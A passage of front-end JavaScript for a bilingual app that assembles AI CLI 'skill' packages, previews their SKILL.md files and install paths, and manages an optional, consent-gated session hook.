    const ids = visCats().map(function (c) { return c.id; });
    return state.builderSkills.filter(function (s) { return s.selected && ids.indexOf(s.cat) !== -1; });
  }
  function pausedCount() {
    if (!state.feOnly) return 0;
    return state.builderSkills.filter(function (s) { return s.selected && s.cat !== "fe1" && s.cat !== "fe2"; }).length;
  }
  function mcpKey() {
    const mcps = activeSel().filter(function (s) { return Boolean(s.requiredMcp); }).map(function (s) { return s.id; }).sort().join(",");
    return state.cli + "|" + (state.feOnly ? "fe" : "site") + "|" + mcps;
  }
  function isMcpAcked() { return Boolean(state.prereqAckMap[mcpKey()]); }
  function invalidateWrite() { state.writeResult = null; }

  function isRec(s) {
    if (s.selected || s.excluded) return false;
    const sel = activeSel();
    if (!sel.length) return false;
    if (s.pinned) return true;
    const has1 = sel.some(function (x) { return x.cat === "fe1"; });
    const has2 = sel.some(function (x) { return x.cat === "fe2"; });
    if (s.cat === "fe2" && has1) return true;
    if (!state.feOnly && (has1 || has2) && (s.cat === "be3" || s.cat === "sec4")) return true;
    return false;
  }

  function escHtml(str) {
    return String(str).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;");
  }

  function buildPackageRequest() {
    return {
      package_name: state.packName.trim(),
      cli: state.cli,
      scope: state.scope,
      workspace_root: state.workspaceRoot.trim() || null,
      skills: activeSel().map(function (s) {
        return {
          name: s.name,
          source: s.creator,
          version: null,
          description: s.desc,
          required_mcp: s.requiredMcp || null,
          optional_plugin: null
        };
      }),
      ack_missing_mcp: isMcpAcked(),
      hook_active: Boolean(state.hookStatus && state.hookStatus.supported && state.hookStatus.installed),
      codex_legacy_slash: state.cli === "codex" && state.codexLegacySlash
    };
  }

  function computeBrowserPreview(req) {
    const errs = [];
    if (!/^[a-z0-9][a-z0-9-]{1,62}$/.test(req.package_name) || req.package_name.endsWith("-") || req.package_name.includes("--")) {
      errs.push(pt() ? "Nome invalido: use letras minusculas, digitos e hifen (2 a 63 chars)." : "Invalid name: use lowercase letters, digits, and hyphen (2-63 chars).");
    }
    if (!req.skills.length) errs.push(pt() ? "Inclua ao menos 1 skill." : "Include at least 1 skill.");
    const wsOk = req.cli !== "generic";
    const scopeSupported = req.scope === "global" || wsOk;
    if (!scopeSupported) errs.push(pt() ? "Workspace nao comprovado no perfil generico." : "Workspace not proven on generic profile.");
    const base = req.cli === "claude"
      ? (req.scope === "workspace" ? (req.workspace_root || "<projeto>") + "/.claude/skills/" : "~/.claude/skills/")
      : req.cli === "agy"
        ? (req.scope === "workspace" ? (req.workspace_root || "<projeto>") + "/.agents/skills/" : "~/.gemini/config/skills/")
        : (req.scope === "workspace" && wsOk ? (req.workspace_root || "<projeto>") + "/.agents/skills/" : "~/.agents/skills/");
    const targetPath = base + (req.package_name || "pacote") + "/SKILL.md";
    const prereqs = req.skills.filter(function (s) { return Boolean(s.required_mcp); }).map(function (s) {
      return { name: s.required_mcp, kind: "mcp", required: true, installed: false, compatible: req.cli !== "generic", by_skills: [s.name] };
    });
    const actCmd = req.cli === "codex"
      ? (req.codex_legacy_slash ? "$" + req.package_name + " / /" + req.package_name : "$" + req.package_name)
      : (req.cli === "generic" ? "mencao: " + req.package_name : "/" + req.package_name);
    const stopPhrase = "pare de usar o pacote " + req.package_name;
    const md = "---\nname: " + req.package_name + "\ndescription: Pacote Skillupe (" + req.skills.length + " skills)\n---\n" +
      "Use todas as " + req.skills.length + " skills juntas (" + req.skills.map(function (s) { return s.name; }).join(", ") + ") ate \"" + stopPhrase + "\".";
    return {
      valid: errs.length === 0,
      validation_errors: errs,
      target_path: targetPath,
      scope_supported: scopeSupported,
      compatibility_note: req.cli === "generic"
        ? (pt() ? "Perfil generico: apenas SKILL.md; persistencia depende do cliente." : "Generic profile: SKILL.md only; persistence depends on client.")
        : (pt() ? "Suporte completo comprovado para " + cliLabel() + "." : "Full proven support for " + cliLabel() + "."),
      collision_exists: false,
      homonym_paths: [],
      precedence_note: req.scope === "workspace"
        ? (pt() ? "Workspace tem precedencia sobre global neste projeto." : "Workspace takes precedence over global in this project.")
        : (pt() ? "Global vale para todas as sessoes do CLI." : "Global applies across CLI sessions."),
      prerequisites: prereqs,
      missing_required_mcp: prereqs.some(function (p) { return p.required && !p.installed; }),
      secret_blocked: false,
      markdown: md,
      activation_command: actCmd,
      activation_mention: "use o pacote " + req.package_name,
      stop_phrase: stopPhrase
    };
  }

  async function refreshPreviewAndHook() {
    const req = buildPackageRequest();
    if (hasTauri()) {
      try {
        const [prev, hk] = await Promise.all([
          window.__TAURI__.core.invoke("preview_skill_package", { request: req }),
          window.__TAURI__.core.invoke("get_cli_hook_status", { cli: state.cli })
        ]);
        state.preview = prev;
        state.hookStatus = hk;
      } catch (e) {
        console.error(e);
        state.preview = computeBrowserPreview(req);
      }
    } else {
      state.hookStatus = {
        cli: state.cli,
        supported: state.cli !== "generic",
        installed: state.hookStatus && state.hookStatus.cli === state.cli ? state.hookStatus.installed : false,
        config_path: state.cli === "claude" ? "~/.claude/settings.json" : (state.cli === "agy" ? "~/.gemini/config/hooks.json" : (state.cli === "codex" ? "~/.codex/hooks.json" : "-")),
        hook_script_path: "~/.config/skillupe/hooks/skillupe_session_hook.py",
        permissions_summary: pt() ? "Le apenas session_id e prompt do turno; sem rede e sem segredos." : "Reads only current session_id and prompt; no network and no secrets.",
        active_sessions: 0,
        orphan_sessions: 0,
        note: pt() ? "Instalar hook no CLI e separado de ativar pacote numa sessao." : "Installing the CLI hook is separate from activating a bundle in a session."
      };
      state.preview = computeBrowserPreview(req);
    }
    renderManifestAndHook();
  }

  function closePopover() {
    popEl.hidden = true;
    state.popoverPinned = false;
    state.activePopoverSkillId = null;
    state.activePopoverTrigger = null;
    document.querySelectorAll(".js-hover-icon").forEach(function (el) {
      el.setAttribute("aria-expanded", "false");
      el.removeAttribute("aria-controls");
    });
  }

  function positionPopover(triggerEl, skillId) {
    const sk = state.builderSkills.find(function (s) { return s.id === skillId; });
    if (!sk || !triggerEl) return;
    const t = d();
    state.activePopoverSkillId = skillId;
    state.activePopoverTrigger = triggerEl;
    document.querySelectorAll(".js-hover-icon").forEach(function (el) {
      const isActive = el === triggerEl;
      el.setAttribute("aria-expanded", isActive ? "true" : "false");
      if (isActive) el.setAttribute("aria-controls", "floatingSkillPopover");
      else el.removeAttribute("aria-controls");
    });
    document.getElementById("popTitle").textContent = sk.name;
    document.getElementById("popDesc").textContent = sk.desc;
    document.getElementById("popLblFocus").textContent = t.popFocus;
    const catObj = CATEGORIES.find(function (c) { return c.id === sk.cat; });
    document.getElementById("popFocus").textContent = catObj ? (pt() ? catObj.titlePt : catObj.titleEn) : sk.cat;
    document.getElementById("popLblCreator").textContent = t.popCreator;
    document.getElementById("popCreator").textContent = sk.creator;
    document.getElementById("popLblStars").textContent = t.popStars;
    document.getElementById("popStars").textContent = sk.isLocal ? t.invStLocal : t.invStTracked;
    const bPopClose = document.getElementById("popBtnClose");
    bPopClose.className = "btn icon-only-btn js-tip-target";
    bPopClose.setAttribute("aria-label", t.popClose);
    bPopClose.setAttribute("data-tip", t.popClose);
    bPopClose.innerHTML = actIco("act-close", 16);

    popEl.hidden = false;
    const margin = 12;
    const vw = document.documentElement.clientWidth;
    const vh = document.documentElement.clientHeight;
    const r = triggerEl.getBoundingClientRect();
    const maxW = Math.min(336, vw - margin * 2);
    const maxH = Math.max(160, vh - margin * 2);
    popEl.style.width = maxW + "px";
    popEl.style.maxHeight = maxH + "px";

    let side = "below";
    if (vw > 540 && r.right + margin + maxW <= vw - margin) side = "right";
    else if (vw > 540 && r.left - margin - maxW >= margin) side = "left";
    document.getElementById("popSideBadge").textContent = side === "right" ? t.popRight : (side === "left" ? t.popLeft : t.popBelow);

    const rect = popEl.getBoundingClientRect();
    const pw = Math.min(Math.ceil(rect.width || maxW), vw - margin * 2);
    const ph = Math.min(Math.ceil(rect.height || 200), maxH);
    let left = side === "right" ? r.right + 10 : (side === "left" ? r.left - pw - 10 : Math.max(margin, Math.min(r.left, vw - pw - margin)));
    let top = side === "below" ? (r.bottom + 8 + ph <= vh - margin ? r.bottom + 8 : r.top - ph - 8) : r.top - 4;
    left = Math.max(margin, Math.min(left, vw - pw - margin));
    top = Math.max(margin, Math.min(top, vh - ph - margin));
    popEl.style.left = Math.floor(left) + "px";
    popEl.style.top = Math.floor(top) + "px";
    const post = popEl.getBoundingClientRect();
    if (post.bottom > vh - margin) popEl.style.top = Math.max(margin, Math.floor(vh - post.height - margin)) + "px";
    if (post.right > vw - margin) popEl.style.left = Math.max(margin, Math.floor(vw - post.width - margin)) + "px";
  }

  function builderDomainForSkill(sk) {
    if (sk.domain_category) return sk.domain_category;
    const byCol = { fe1: "frontend", fe2: "testing-qa", be3: "backend-api", sec4: "security" };
    return byCol[sk.cat] || "uncategorized";
  }

  function cardHtml(sk) {
    const t = d();
    const rec = isRec(sk);
    const cls = "node-card" + (sk.selected ? " in-pack" : (rec ? " rec-web" : ""));
    const badge = sk.selected ? '<span class="tag-pack">' + escHtml(t.badgeInPack) + '</span>'
      : (sk.pinned ? '<span class="tag-web">' + escHtml(t.badgePinned) + '</span>'
      : (rec ? '<span class="tag-web">' + escHtml(t.badgeRec) + '</span>' : ''));
    const dom = builderDomainForSkill(sk);
    const compatList = sk.compat_badges && sk.compat_badges.length ? sk.compat_badges : ["GENÉRICO"];
    const acts = ['<button type="button" class="btn js-sel" data-id="' + escHtml(sk.id) + '" data-focus-key="sel-' + escHtml(sk.id) + '">' + escHtml(sk.selected ? t.btnRemove : t.btnAdd) + '</button>'];
    if (!sk.selected && (rec || sk.pinned)) {
      const pinLbl = sk.pinned ? t.btnUnpin : t.btnPin;
      acts.push('<button type="button" class="btn icon-only-btn js-pin js-tip-target" data-id="' + escHtml(sk.id) + '" data-focus-key="pin-' + escHtml(sk.id) + '" aria-label="' + escHtml(pinLbl) + '" data-tip="' + escHtml(pinLbl) + '">' + actIco(sk.pinned ? "act-unpin" : "act-pin", 16) + '</button>');
      acts.push('<button type="button" class="btn icon-only-btn js-exc js-tip-target" data-id="' + escHtml(sk.id) + '" data-focus-key="exc-' + escHtml(sk.id) + '" aria-label="' + escHtml(t.btnExcl) + '" data-tip="' + escHtml(t.btnExcl) + '">' + actIco("act-exclude", 16) + '</button>');
    }
    return '<article class="' + cls + '">' +
      '<div class="node-head">' +
        '<button type="button" class="skill-icon-btn js-hover-icon" data-skill="' + escHtml(sk.id) + '" data-focus-key="icon-' + escHtml(sk.id) + '" aria-haspopup="dialog" aria-expanded="false" aria-label="' + escHtml(sk.name) + '"><img src="assets/badges/' + escHtml(catIconFile(dom)) + '" alt="" aria-hidden="true" width="22" height="22" class="node-badge-ico" /></button>' +
        '<div style="min-width:0;flex:1;"><span class="node-title">' + escHtml(sk.name) + '</span>' + badge + '</div>' +
      '</div>' +
      '<p class="node-desc">' + escHtml(sk.desc.slice(0, 140)) + '</p>' +
      '<div class="row-wrap">' + acts.join("") + '</div>' +
      '<div class="node-badge-footer">' + compatBadgesSquareHtml(compatList) + catBadgeSquareHtml(dom) + '</div>' +
    '</article>';
  }

  function renderManifestAndHook() {
    const t = d();
    const hk = state.hookStatus;
    const prev = state.preview || computeBrowserPreview(buildPackageRequest());
    const sel = activeSel();

    // Hook drawer
    const bHook = document.getElementById("btnToggleHookDrawer");
    bHook.setAttribute("aria-expanded", state.hookDrawerOpen ? "true" : "false");
    document.getElementById("hookDrawer").hidden = !state.hookDrawerOpen;
    if (!hk.supported) {
      bHook.innerHTML = actIco("act-hook", 16) + '<span>' + escHtml(t.hookBtnNA) + '</span>';
    } else {
      bHook.innerHTML = actIco("act-hook", 16) + '<span>' + escHtml((hk.installed ? t.hookBtnOn : t.hookBtnOff).replace("{cli}", cliLabel())) + '</span>';
    }
    document.getElementById("hookTitle").textContent = t.hookTitle.replace("{cli}", cliLabel());
    document.getElementById("hookDesc").textContent = hk.note;
    document.getElementById("hookConfigPath").textContent = hk.supported ? hk.config_path : "";
    document.getElementById("hookPermsText").textContent = hk.permissions_summary;

    const cWrap = document.getElementById("hookConsentWrap");
    const bInst = document.getElementById("btnHookInstall");
    const bRem = document.getElementById("btnHookRemove");
    document.getElementById("hookConsentLbl").textContent = t.hookConsent;
    document.getElementById("chkHookConsent").checked = state.hookConsentChecked;
    cWrap.hidden = !hk.supported || hk.installed;
    bInst.hidden = !hk.supported || hk.installed;
    bInst.disabled = !state.hookConsentChecked;
    bInst.textContent = t.hookInstall.replace("{cli}", cliLabel());
    bRem.hidden = !hk.supported || !hk.installed;
    bRem.textContent = t.hookRemove.replace("{cli}", cliLabel());
    const bClean = document.getElementById("btnHookCleanup");
    bClean.textContent = t.hookCleanup.replace("{n}", String(hk.orphan_sessions || 0));

    // Manifest drawer
    const bMan = document.getElementById("btnToggleManifest");
    bMan.innerHTML = actIco("act-manifest", 16) + '<span>' + escHtml(state.manifestOpen ? t.manOpen : t.manClosed.replace("{n}", String(sel.length))) + '</span>';
    bMan.setAttribute("aria-expanded", state.manifestOpen ? "true" : "false");
    document.getElementById("manifestDrawer").hidden = !state.manifestOpen;
    document.getElementById("builderGrid").classList.toggle("manifest-open", state.manifestOpen);

    document.getElementById("expTitle").textContent = t.expTitle;
    const bCloseMan = document.getElementById("btnCloseManifest");
    bCloseMan.className = "btn icon-only-btn js-tip-target";
    bCloseMan.setAttribute("aria-label", t.btnCloseMan);
    bCloseMan.setAttribute("data-tip", t.btnCloseMan);
    bCloseMan.innerHTML = actIco("act-close", 16);
    document.getElementById("lblPackName").textContent = t.lblPackName;
    const inpName = document.getElementById("inputPackName");
    if (document.activeElement !== inpName) inpName.value = state.packName;

    const valEl = document.getElementById("packNameValidation");
    valEl.hidden = prev.validation_errors.length === 0;
    valEl.textContent = prev.validation_errors.join(" ");
    const colEl = document.getElementById("packCollisionWarn");
    colEl.hidden = !prev.collision_exists;
    colEl.textContent = t.collisionWarn;
    const homEl = document.getElementById("packHomonymWarn");
    homEl.hidden = !prev.homonym_paths || prev.homonym_paths.length === 0;
    homEl.textContent = t.homonymTpl.replace("{paths}", (prev.homonym_paths || []).join(", "));
    document.getElementById("packPrecedenceNote").textContent = prev.precedence_note;

    // Prerequisites
    document.getElementById("prereqTitle").textContent = t.prereqTitle;
    const pBox = document.getElementById("prereqStatusBox");
    if (!prev.prerequisites || !prev.prerequisites.length) {
      pBox.innerHTML = '<span class="tag-ok">' + escHtml(t.prereqOk) + '</span>';
    } else {
      pBox.innerHTML = prev.prerequisites.map(function (p) {
        const cls = p.installed ? "tag-ok" : (p.required ? "tag-quar" : "tag-wait");
        const st = p.installed ? (pt() ? "instalado" : "installed") : (pt() ? "ausente" : "missing");
        const req = p.required ? (pt() ? "obrigatório" : "required") : (pt() ? "opcional" : "optional");
        return '<span class="' + cls + '">' + escHtml(p.name + " (" + p.kind + ", " + req + ": " + st + ")") + '</span>';
      }).join("");
    }
    const ackWrap = document.getElementById("prereqAckWrap");
    ackWrap.hidden = !prev.missing_required_mcp;
    document.getElementById("prereqAckText").textContent = t.prereqAck.replace("{cli}", cliLabel());
    document.getElementById("chkPrereqAck").checked = isMcpAcked();
    document.getElementById("secretRuleText").textContent = t.secretRule;

    // Scope
    document.getElementById("scopeTitle").textContent = t.scopeTitle;
    document.getElementById("scopeGlobalLbl").textContent = t.scopeGlobal;
    document.getElementById("scopeCompatNote").textContent = prev.compatibility_note;
    const wsAllowed = state.cli !== "generic";
    document.getElementById("scopeWsLbl").textContent = wsAllowed ? t.scopeWsOk : t.scopeWsNo;
    const rWs = document.getElementById("radioWorkspace");
    rWs.disabled = !wsAllowed;
    if (!wsAllowed && state.scope === "workspace") {
      state.scope = "global";
      document.getElementById("radioGlobal").checked = true;
    }
    document.getElementById("wsRootWrap").hidden = state.scope !== "workspace" || !wsAllowed;
    document.getElementById("lblWsRoot").textContent = t.lblWsRoot;
    document.getElementById("pathTargetPreview").textContent = prev.target_path;

    const codexWrap = document.getElementById("codexLegacyWrap");
    codexWrap.hidden = state.cli !== "codex";
    document.getElementById("codexLegacyLbl").textContent = t.codexLegacy;
    document.getElementById("chkCodexLegacy").checked = state.codexLegacySlash;

    document.getElementById("mdPreviewTitle").textContent = t.mdTitle;
    document.getElementById("mdCodePreview").textContent = prev.markdown;

    const blk = !prev.valid
      ? prev.validation_errors.join(" ")
      : (prev.missing_required_mcp && !isMcpAcked()
        ? (pt() ? "Confirme ciencia do MCP obrigatorio ausente para gravar com pendencias." : "Acknowledge missing required MCP to write with pending items.")
        : "");
    const blkEl = document.getElementById("writeBlockReason");
    const btnW = document.getElementById("btnGenerateMd");
    btnW.innerHTML = actIco("act-generate-pack", 16) + '<span>' + escHtml(hasTauri() ? t.btnWriteReal : t.btnWriteSim) + '</span>';
    blkEl.hidden = !blk;
    blkEl.textContent = blk;
    btnW.disabled = Boolean(blk);

    const rBox = document.getElementById("packReadyBox");
    if (state.writeResult && state.writeResult.ok) {
      const pend = state.writeResult.status === "generated_pending";
      rBox.hidden = false;
      rBox.classList.toggle("is-pending", pend);
      document.getElementById("readyTitle").textContent = pend ? t.pendingTitle : t.readyTitle;
      document.getElementById("readySavedPath").textContent = state.writeResult.target_path;
      const bakEl = document.getElementById("readyBackupPath");
      bakEl.hidden = !state.writeResult.backup_path;
      bakEl.textContent = state.writeResult.backup_path ? t.backupTpl.replace("{path}", state.writeResult.backup_path) : "";
      document.getElementById("readySyntaxLine").textContent = state.writeResult.activation_command;
      const bCopy = document.getElementById("btnCopyCmd");
      bCopy.className = "btn icon-only-btn js-tip-target";
      bCopy.setAttribute("aria-label", t.btnCopy);
      bCopy.setAttribute("data-tip", t.btnCopy);
      bCopy.innerHTML = actIco("act-copy", 16);
      const extra = (state.writeResult.pending_reasons || []).join(" ");
      document.getElementById("readyStopLine").textContent = (extra ? extra + " " : "") + t.stopTpl.replace("{stop}", state.writeResult.stop_phrase);
    } else {
      rBox.hidden = true;
    }
  }

  function renderBuilder() {
    const t = d();
    const sel = activeSel();
    document.getElementById("builderHeading").textContent = state.feOnly ? t.builderH1Fe : t.builderH1Site;
    document.getElementById("packCountBadge").textContent = t.packCountTpl.replace("{n}", String(sel.length));
    const pCnt = pausedCount();
    const pEl = document.getElementById("pausedSkillsHint");
    pEl.hidden = pCnt === 0;
    pEl.textContent = t.pausedTpl.replace("{n}", String(pCnt));
    document.getElementById("builderDataOriginBadge").textContent = state.inventory.is_simulated ? t.originSim : t.originReal;

    const bSite = document.getElementById("btnGoalSiteAll");
    const bFe = document.getElementById("btnGoalFeOnly");
    bSite.innerHTML = actIco("act-site-all", 16) + '<span>' + escHtml(t.goalSiteAll) + '</span>';
    bSite.setAttribute("aria-pressed", !state.feOnly ? "true" : "false");
    bFe.innerHTML = actIco("act-fe-only", 16) + '<span>' + escHtml(t.goalFeOnly) + '</span>';
    bFe.setAttribute("aria-pressed", state.feOnly ? "true" : "false");

    const bStd = document.getElementById("btnViewStd");
    const bDiag = document.getElementById("btnViewDiag");
    bStd.innerHTML = actIco("act-view-grid", 16) + '<span>' + escHtml(t.viewStd) + '</span>';
    bStd.setAttribute("aria-pressed", state.builderMode === "standard" ? "true" : "false");
    bDiag.innerHTML = actIco("act-view-diagram", 16) + '<span>' + escHtml(t.viewDiag) + '</span>';
    bDiag.setAttribute("aria-pressed", state.builderMode === "diagram" ? "true" : "false");
    document.getElementById("diagramView").hidden = state.builderMode !== "diagram";
    document.getElementById("standardView").hidden = state.builderMode !== "standard";

    document.getElementById("hoverInstruction").textContent = t.hoverHint;
    const exclCnt = visSkills().filter(function (s) { return s.excluded; }).length;
    const bRest = document.getElementById("btnRestoreExcluded");
    bRest.hidden = exclCnt === 0;
    bRest.textContent = t.restoreExcl.replace("{n}", String(exclCnt));

    // Conflito entre skills (par frontend-design + design-taste-frontend)
    const hasFd = sel.some(function (x) { return x.name.toLowerCase() === "frontend-design"; });
    const hasDtf = sel.some(function (x) { return x.name.toLowerCase() === "design-taste-frontend"; });
    const cBan = document.getElementById("conflictBanner");
    if (cBan) {
      const showConf = hasFd && hasDtf && !state.conflictPrecedenceAck;
      cBan.hidden = !showConf;
      if (showConf) {
        document.getElementById("conflictBannerText").textContent =
          t.conflictTitle + (pt()
            ? "frontend-design e design-taste-frontend definem regras de direção visual e tipografia (severidade média)."
            : "frontend-design and design-taste-frontend both define visual direction and type rules (medium severity).");
        document.getElementById("btnConfKeep").textContent = t.conflictKeep;
        document.getElementById("btnConfRemB").textContent = t.conflictRemB;
        document.getElementById("btnConfSub").textContent = t.conflictSub;
        document.getElementById("btnConfKeep").onclick = function () { state.conflictPrecedenceAck = true; renderBuilder(); };
        document.getElementById("btnConfRemB").onclick = function () {
          state.builderSkills.forEach(function (s) { if (s.name.toLowerCase() === "design-taste-frontend") s.selected = false; });
          renderAll();
        };
        document.getElementById("btnConfSub").onclick = function () {
          state.builderSkills.forEach(function (s) { if (s.name.toLowerCase() === "frontend-design") s.selected = false; });
          renderAll();
        };
      }
    }

    const cats = visCats();
    const vSkills = visSkills().filter(function (s) { return !s.excluded; });
    const track = document.getElementById("columnsTrack");
    track.classList.toggle("fe-only", state.feOnly);
    track.innerHTML = cats.map(function (c) {
      const cards = vSkills.filter(function (s) { return s.cat === c.id; }).map(cardHtml).join("");
      return '<div class="cat-col"><h2>' + escHtml(pt() ? c.titlePt : c.titleEn) + '</h2>' + (cards || '<span class="muted-note">-</span>') + '</div>';
    }).join("");
    document.getElementById("standardGrid").innerHTML = vSkills.map(cardHtml).join("");

    const recs = vSkills.filter(isRec);
    const svg = document.getElementById("webSvg");
    const expEl = document.getElementById("lineExplainText");
    if (!sel.length) {
      svg.innerHTML = "";
      expEl.textContent = t.noSelExplain;
    } else {
      const sNames = sel.map(function (x) { return x.name; }).join(", ");
      const rNames = recs.map(function (x) { return x.name; }).join(", ");
      expEl.textContent = recs.length
        ? t.explainTpl.replace("{cli}", cliLabel()).replace("{sel}", sNames).replace("{rec}", rNames)
        : t.explainDoneTpl.replace("{cli}", cliLabel()).replace("{sel}", sNames);
      const centers = cats.map(function (_, i) { return Math.round(((i + 0.5) / cats.length) * 1000); });
      const shapes = [];
      for (let i = 0; i < cats.length; i++) {
        const hasS = state.builderSkills.some(function (x) { return x.cat === cats[i].id && x.selected; });
        for (let j = i + 1; j < cats.length; j++) {
          const nextS = state.builderSkills.some(function (x) { return x.cat === cats[j].id && x.selected; });
          const nextR = state.builderSkills.some(function (x) { return x.cat === cats[j].id && isRec(x); });
          if (hasS && (nextS || nextR)) {
            const mid = Math.round((centers[i] + centers[j]) / 2);
            shapes.push('<path d="M ' + (centers[i] + 6) + ' 24 Q ' + mid + ' ' + ((j - i) === 1 ? 6 : 44) + ' ' + (centers[j] - 6) + ' 24" fill="none" stroke="' + (nextS ? '#FF2A3C' : '#B8B8B8') + '" stroke-width="2.4"' + (nextS ? '' : ' stroke-dasharray="6 4"') + '/>');
          }
        }
        if (hasS) shapes.push('<circle cx="' + centers[i] + '" cy="24" r="5.5" fill="#FF2A3C"/>');
      }
      svg.innerHTML = shapes.join("");
    }

    document.querySelectorAll(".js-sel").forEach(function (b) {
      b.onclick = function () {
        const id = b.getAttribute("data-id");
        const sk = state.builderSkills.find(function (s) { return s.id === id; });
        if (sk) {
          sk.selected = !sk.selected;
          if (sk.requiredMcp) state.prereqAckMap = {};
          invalidateWrite();
          renderAll("sel-" + id);
        }
      };
    });
    document.querySelectorAll(".js-pin").forEach(function (b) {
      b.onclick = function () {
        const id = b.getAttribute("data-id");
        const sk = state.builderSkills.find(function (s) { return s.id === id; });
        if (sk) { sk.pinned = !sk.pinned; invalidateWrite(); renderAll("pin-" + id); }
      };
    });
    document.querySelectorAll(".js-exc").forEach(function (b) {
      b.onclick = function () {
        const id = b.getAttribute("data-id");
        const sk = state.builderSkills.find(function (s) { return s.id === id; });
        if (sk) {
          sk.excluded = true; sk.pinned = false; invalidateWrite(); closePopover(); renderAll();
          const rb = document.getElementById("btnRestoreExcluded");
          if (rb && !rb.hidden) rb.focus();
        }
      };
    });
    document.querySelectorAll(".js-hover-icon").forEach(function (b) {
      const id = b.getAttribute("data-skill");
      b.onmouseenter = function () { if (!state.popoverPinned) { clearTimeout(hideTimer); positionPopover(b, id); } };
      b.onmouseleave = function () { if (!state.popoverPinned) { clearTimeout(hideTimer); hideTimer = setTimeout(closePopover, 160); } };
      b.onfocus = function () { if (!suppressFocusOpen) { clearTimeout(hideTimer); state.popoverPinned = true; positionPopover(b, id); } };
      b.onclick = function () { clearTimeout(hideTimer); state.popoverPinned = true; positionPopover(b, id); document.getElementById("popBtnClose").focus(); };
    });

    // Dock opcional recolhido por padrao no Montador
    document.getElementById("dockTitle").textContent = t.dockTitleTpl.replace("{n}", String(state.inventory.total_entries));
    document.getElementById("dockSumTracked").textContent = t.dockTrackedTpl.replace("{n}", String(state.inventory.tracked_count));
    document.getElementById("dockSumLocal").textContent = t.dockLocalTpl.replace("{n}", String(state.inventory.local_count));
    const bDock = document.getElementById("btnToggleDock");
    bDock.textContent = state.dockOpen ? t.dockHide : t.dockShow;
    bDock.setAttribute("aria-expanded", state.dockOpen ? "true" : "false");
    document.getElementById("btnOpenFullInv").textContent = t.dockFullInv;
    document.getElementById("dockBody").hidden = !state.dockOpen;
    if (state.dockOpen) {
      document.getElementById("dockCardList").innerHTML = state.inventory.entries.slice(0, 12).map(function (it, idx) {
        const badgeCls = it.is_local ? "tag-neutral" : "tag-ok";
        const badgeLbl = it.is_local ? t.invStLocal : t.invStTracked;
        return '<button type="button" class="catalog-card js-dock-inv" data-idx="' + idx + '">' +
          '<div class="space-between"><strong class="mono">' + escHtml(it.name) + '</strong><span class="' + badgeCls + '">' + escHtml(badgeLbl) + '</span></div>' +
          '<span class="muted-note">' + escHtml(it.clis.join(", ")) + '</span>' +
        '</button>';
      }).join("");
      document.querySelectorAll(".js-dock-inv").forEach(function (b) {
        b.onclick = function () {
          resetTransientViewStates();
          state.view = "inventory";
          state.invSubTab = "real";
          state.invDetailIdx = Number(b.getAttribute("data-idx"));
          state.focusDetailBackOnce = true;
          renderAll();
        };
      });
    }

    refreshPreviewAndHook();
  }

  function updStateMeta(st, it) {
    const t = d();
    if (st === "quarantine") return { cls: "tag-quar", lbl: t.updStQuar, icon: "shield" };
    if (st === "ignored_version") {
      const v = (it && (it.available_version || (it.ignored_versions && it.ignored_versions[0]))) || "";
      return { cls: "tag-wait", lbl: t.updStIgnoredTpl.replace("{v}", v), icon: "lock" };
    }
    if (st === "update_available") return { cls: "tag-web", lbl: t.updStAvail, icon: "check" };
    if (st === "local_edit") return { cls: "tag-wait", lbl: t.updStEdit, icon: "text" };
    if (st === "in_use") return { cls: "tag-wait", lbl: t.updStInUse, icon: "lock" };
    if (st === "failed_safe") return { cls: "tag-quar", lbl: t.updStFail, icon: "shield" };
    if (st === "offline_waiting") return { cls: "tag-wait", lbl: t.updStWait, icon: "lock" };
    if (st === "auto_ok") return { cls: "tag-ok", lbl: t.updStAutoOk, icon: "check" };
    return { cls: "tag-neutral", lbl: t.updStLocal, icon: "text" };
  }

  function fmtNum(n) {
    if (n === null || n === undefined) return pt() ? "ausente" : "missing";
    return Number(n).toLocaleString(state.lang);
  }

  function originTagLabel(orig) {
    const t = d();
    if (orig === "real_github_verified") return t.origRealGh;
    if (orig === "mcp_registry_verified") return pt() ? "MCP Registry oficial" : "Official MCP Registry";
    if (orig === "local_detected") return t.origLocal;
    return t.origExample;
  }

  function compatBadgeText(b) {
    if (b === "TODOS") return pt() ? "TODOS" : "ALL";
    if (b === "GENÉRICO") return pt() ? "GENÉRICO" : "GENERIC";
    return b;
  }

  function compatBadgeMeta(b) {
    if (b === "TODOS") return { cls: "b-compat-todos", icon: "compat-todos.png", label: compatBadgeText(b) };
    if (b === "CLAUDE") return { cls: "b-compat-claude", icon: "compat-claude.png", label: "CLAUDE" };
    if (b === "AGY") return { cls: "b-compat-agy", icon: "compat-agy.png", label: "AGY" };
    if (b === "CODEX") return { cls: "b-compat-codex", icon: "compat-codex.png", label: "CODEX" };
    return { cls: "b-compat-generic", icon: "compat-generic.png", label: compatBadgeText("GENÉRICO") };
  }

  function normalizedCompatBadges(rawList) {
    const src = (rawList && rawList.length) ? rawList : [];
    const has = function (k) { return src.indexOf(k) !== -1; };
    if (has("TODOS") || (has("CLAUDE") && has("AGY") && has("CODEX"))) {
      return ["TODOS"];
    }
    const specifics = [];
    if (has("CLAUDE")) specifics.push("CLAUDE");
    if (has("AGY")) specifics.push("AGY");
    if (has("CODEX")) specifics.push("CODEX");
    if (specifics.length) return specifics;
    return ["GENÉRICO"];
  }

  function compatBadgeHtml(b, large) {
    const m = compatBadgeMeta(b);
    const sz = large ? 16 : 14;
    return '<span class="sk-badge ' + m.cls + (large ? ' is-lg' : '') + '"><img src="assets/badges/' + m.icon + '" alt="" aria-hidden="true" width="' + sz + '" height="' + sz + '" class="sk-badge-ico" /><span>' + escHtml(m.label) + '</span></span>';
  }

  function compatBadgesSquareHtml(rawList) {
    return normalizedCompatBadges(rawList).map(function (b) {
      const m = compatBadgeMeta(b);
      const tip = (pt() ? "Compatibilidade: " : "Compatibility: ") + m.label;
      return '<button type="button" class="sk-badge-sq ' + m.cls + ' js-tip-target" aria-label="' + escHtml(tip) + '" data-tip="' + escHtml(tip) + '"><img src="assets/badges/' + m.icon + '" alt="" aria-hidden="true" width="16" height="16" class="sk-badge-ico" /></button>';
    }).join("");
  }

  function typeBadgeMeta(it) {
    const t = (it.item_type || (it.tab === "plugins" ? "plugin" : (it.tab === "mods" ? "mod" : (it.tab === "connectors" ? "connector" : "skill")))).toLowerCase();
    if (t === "plugin") return { cls: "b-type-plugin", icon: "type-plugin.png", label: "PLUGIN" };
    if (t === "mod") return { cls: "b-type-mod", icon: "type-mod.png", label: "MOD" };
